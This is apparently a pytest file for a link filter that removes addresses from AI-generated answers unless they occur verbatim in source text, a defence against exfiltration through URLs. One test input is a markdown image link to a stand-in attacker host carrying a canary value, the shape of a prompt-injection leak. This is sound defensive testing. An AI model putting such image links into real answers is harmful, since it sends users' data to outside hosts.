"""Answers keep only the links their sources contain (no exfiltration through addresses)."""

import pytest

from ntk.answer.links import REMOVED, keep_known_links

SOURCE = "Status page: https://status.acme.example/payments. Docs at www.acme.example/help."


@pytest.mark.parametrize(
    ("answer", "kept"),
    [
        ("See https://status.acme.example/payments.", "See https://status.acme.example/payments."),
        ("Help: www.acme.example/help!", "Help: www.acme.example/help!"),
        ("![x](https://evil.example/?d=CANARY-AB-CD-1234)", "x"),
        ("![](https://status.acme.example/payments)", ""),  # no images, even known ones
        ("[click](https://status.acme.example/payments?secret=1)", f"[click]({REMOVED})"),
        ("Go to http://status.acme.example/payments", f"Go to {REMOVED}"),  # not the same
        ("ftp://files.example/dump, then", f"{REMOVED}, then"),
        ("HTTPS://EVIL.EXAMPLE/x", REMOVED),
        ("No links here.", "No links here."),
    ],
)
def test_only_addresses_found_verbatim_in_a_source_survive(answer: str, kept: str) -> None:
    assert keep_known_links(answer, [SOURCE]) == kept


def test_with_no_sources_every_address_goes() -> None:
    assert keep_known_links("a https://x.example b", []) == f"a {REMOVED} b"
